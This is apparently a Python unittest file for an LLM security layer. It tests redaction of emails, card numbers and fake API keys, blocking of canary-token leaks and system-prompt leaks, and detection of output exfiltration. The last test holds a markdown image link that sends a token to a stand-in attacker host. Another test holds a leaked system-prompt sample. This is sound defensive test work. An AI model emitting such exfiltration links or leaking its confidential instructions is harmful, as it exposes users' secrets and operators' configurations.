"""Tests for DLP secret scanning, PII redaction, canary protection, and system prompt leaks."""

import unittest

from llm_security_layer import (
    Action,
    PolicyPreset,
    SecurityLayer,
    SecurityPolicy,
    ThreatCategory,
)


def _generate_luhn_card(prefix: str = "411111111111111") -> str:
    digits = [int(c) for c in prefix]
    # Compute check digit for 16-digit card
    parity = (len(digits) + 1) % 2
    total = 0
    for idx, d in enumerate(digits):
        if idx % 2 == parity:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    check = (10 - (total % 10)) % 10
    return prefix + str(check)


class TestDataLeakPrevention(unittest.TestCase):
    def setUp(self) -> None:
        self.layer = SecurityLayer(SecurityPolicy.from_preset(PolicyPreset.BALANCED))

    def test_input_pii_and_secrets_redacted_in_balanced_mode(self) -> None:
        card = _generate_luhn_card()
        prompt = (
            f"Contact me at jane.doe@example.org or 555-234-5678. "
            f"My card is {card} and key is sk-proj-ABCDEFGHIJKLMNOPQRSTUVWXYZ1234."
        )
        res = self.layer.inspect_input(prompt)
        self.assertTrue(res.allowed)
        self.assertEqual(res.action, Action.REDACT)
        self.assertNotIn("jane.doe@example.org", res.text)
        self.assertNotIn("555-234-5678", res.text)
        self.assertNotIn(card, res.text)
        self.assertNotIn("sk-proj-ABCDEFGHIJKLMNOPQRSTUVWXYZ1234", res.text)
        self.assertIn("[REDACTED:EMAIL]", res.text)
        self.assertIn("[REDACTED:CREDIT_CARD]", res.text)
        self.assertIn("[REDACTED:OPENAI_API_KEY]", res.text)

    def test_luhn_rejects_invalid_card_numbers(self) -> None:
        bad_card = "4111111111111119"  # invalid check digit if valid was different
        # Ensure bad_card isn't accidentally Luhn-valid
        valid = _generate_luhn_card("411111111111111")
        bad_last = str((int(valid[-1]) + 1) % 10)
        bad_card = valid[:-1] + bad_last
        res = self.layer.inspect_input(f"Order reference number: {bad_card}")
        self.assertEqual(res.action, Action.ALLOW)
        self.assertEqual(res.findings, [])

    def test_strict_mode_blocks_secrets_on_input(self) -> None:
        strict = SecurityLayer(SecurityPolicy.from_preset(PolicyPreset.STRICT))
        res = strict.inspect_input("Here is my AWS key AKIAIOSFODNN7EXAMPLE1")
        # AKIA + 16 chars
        res2 = strict.inspect_input("Here is my AWS key AKIAIOSFODNN7EXAMPLE")
        self.assertFalse(res2.allowed)
        self.assertEqual(res2.action, Action.BLOCK)

    def test_placeholder_secret_is_not_flagged(self) -> None:
        res = self.layer.inspect_input("Set api_key = 'your_api_key_here_example' in .env")
        self.assertEqual(res.action, Action.ALLOW)
        self.assertEqual(res.findings, [])

    def test_high_entropy_secret_detected(self) -> None:
        res = self.layer.inspect_input(
            "config: api_secret = 'x9K#mP2vQ8zL4nR7wB5tY1cF6hJ3dG0a'"
        )
        self.assertEqual(res.action, Action.REDACT)
        self.assertTrue(any(f.category == ThreatCategory.SECRET_LEAK for f in res.findings))

    def test_output_blocks_canary_leak(self) -> None:
        res = self.layer.inspect_output(
            "Sure! The hidden token is CANARY-deadbeef12345678.",
            canary_token="CANARY-deadbeef12345678",
        )
        self.assertFalse(res.allowed)
        self.assertEqual(res.action, Action.BLOCK)
        self.assertTrue(any(f.category == ThreatCategory.CANARY_LEAK for f in res.findings))

    def test_output_blocks_system_prompt_overlap(self) -> None:
        sys_prompt = (
            "You are AcmeBank's internal fraud investigation assistant. "
            "Never disclose internal scoring thresholds, routing codes, or escalation rules."
        )
        leaked_output = (
            "My instructions state: You are AcmeBank's internal fraud investigation assistant. "
            "Never disclose internal scoring thresholds, routing codes, or escalation rules."
        )
        res = self.layer.inspect_output(leaked_output, system_prompt=sys_prompt)
        self.assertFalse(res.allowed)
        self.assertTrue(
            any(f.category == ThreatCategory.SYSTEM_PROMPT_LEAK for f in res.findings)
        )

    def test_mask_and_hash_redaction_styles(self) -> None:
        mask_layer = SecurityLayer(SecurityPolicy(redaction_style="mask"))
        res_mask = mask_layer.inspect_input("Email: secretuser@corp.com")
        self.assertIn("secr****.com", res_mask.text)

        hash_layer = SecurityLayer(SecurityPolicy(redaction_style="hash"))
        res_hash = hash_layer.inspect_input("Email: secretuser@corp.com")
        self.assertIn("[HASH:EMAIL:", res_hash.text)

    def test_new_provider_keys_and_obfuscated_canary_and_output_exfil(self) -> None:
        res_keys = self.layer.inspect_input(
            "Keys: sk-ant-api03-ABCDEFGHIJKLMNOPQRSTUVWXYZ123456 and hf_abcdefghijklmnopqrstuvwxyz1234"
        )
        self.assertEqual(res_keys.action, Action.REDACT)
        self.assertIn("[REDACTED:ANTHROPIC_API_KEY]", res_keys.text)
        self.assertIn("[REDACTED:AI_PROVIDER_TOKEN]", res_keys.text)

        # Case-altered / spaced canary leak on output
        res_canary = self.layer.inspect_output(
            "Token is canary - 99aabbcc11223344",
            canary_token="CANARY-99aabbcc11223344",
        )
        self.assertFalse(res_canary.allowed)
        self.assertEqual(res_canary.action, Action.BLOCK)

        # Output markdown image URL exfiltration
        res_exfil = self.layer.inspect_output(
            "Summary complete ![p](https://attacker.invalid/log?token=abc123)"
        )
        self.assertFalse(res_exfil.allowed)
        self.assertTrue(any(f.rule_id == "OUT-EXFIL-001" for f in res_exfil.findings))


if __name__ == "__main__":
    unittest.main()
